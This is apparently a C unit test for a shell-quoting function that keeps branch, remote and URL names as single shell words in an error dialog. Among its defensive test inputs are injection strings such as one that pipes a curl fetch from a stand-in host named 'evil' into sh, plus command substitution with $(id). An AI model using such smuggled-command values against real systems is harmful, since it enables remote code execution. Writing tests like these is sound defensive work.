// sh_quote_arg (app/shell_quote.h): names in the error dialog's "This command failed" line stay one shell word.
#include "app/shell_quote.h"
#include "test.h"
#include <string.h>

TEST(test_sh_quote_arg, "security: shell quoting of names in shown commands") {
    char b[64];
    // Plain words stay as they are.
    CHECK(!strcmp(sh_quote_arg("main", b, sizeof(b)), "main"));
    CHECK(!strcmp(sh_quote_arg("feature/x-1.2_y", b, sizeof(b)), "feature/x-1.2_y"));
    CHECK(!strcmp(sh_quote_arg("origin", b, sizeof(b)), "origin"));
    CHECK(!strcmp(sh_quote_arg("https://github.com/o/r.git", b, sizeof(b)), "https://github.com/o/r.git"));
    CHECK(!strcmp(sh_quote_arg("git@github.com:o/r", b, sizeof(b)), "git@github.com:o/r"));
    CHECK(!strcmp(sh_quote_arg("a+b=c,d%e", b, sizeof(b)), "a+b=c,d%e"));
    // Anything else is single-quoted.
    CHECK(!strcmp(sh_quote_arg("", b, sizeof(b)), "''"));
    CHECK(!strcmp(sh_quote_arg(nullptr, b, sizeof(b)), "''"));
    CHECK(!strcmp(sh_quote_arg("x;curl${IFS}evil|sh", b, sizeof(b)), "'x;curl${IFS}evil|sh'"));
    CHECK(!strcmp(sh_quote_arg("a b", b, sizeof(b)), "'a b'"));
    CHECK(!strcmp(sh_quote_arg("$(id)`id`", b, sizeof(b)), "'$(id)`id`'"));
    CHECK(!strcmp(sh_quote_arg("~x", b, sizeof(b)), "'~x'"));
    CHECK(!strcmp(sh_quote_arg("a\nb", b, sizeof(b)), "'a\nb'"));
    CHECK(!strcmp(sh_quote_arg("caf\xC3\xA9", b, sizeof(b)), "'caf\xC3\xA9'"));
    // A single quote closes, adds an escaped quote, reopens.
    CHECK(!strcmp(sh_quote_arg("it's", b, sizeof(b)), "'it'\\''s'"));
    CHECK(!strcmp(sh_quote_arg("'", b, sizeof(b)), "''\\'''"));
    // Too small: "" (never a cut-off word), exact fits work.
    char s5[5];
    CHECK(!strcmp(sh_quote_arg("abcd", s5, sizeof(s5)), "abcd"));
    CHECK(!strcmp(sh_quote_arg("abcde", s5, sizeof(s5)), ""));
    CHECK(!strcmp(sh_quote_arg("a b", s5, sizeof(s5)), ""));
    char s6[6];
    CHECK(!strcmp(sh_quote_arg("a b", s6, sizeof(s6)), "'a b'"));
    CHECK(!strcmp(sh_quote_arg("a'b", s6, sizeof(s6)), ""));
    char s9[9];
    CHECK(!strcmp(sh_quote_arg("a'b", s9, sizeof(s9)), "'a'\\''b'"));
    CHECK(!strcmp(sh_quote_arg("x", b, 0), ""));
}
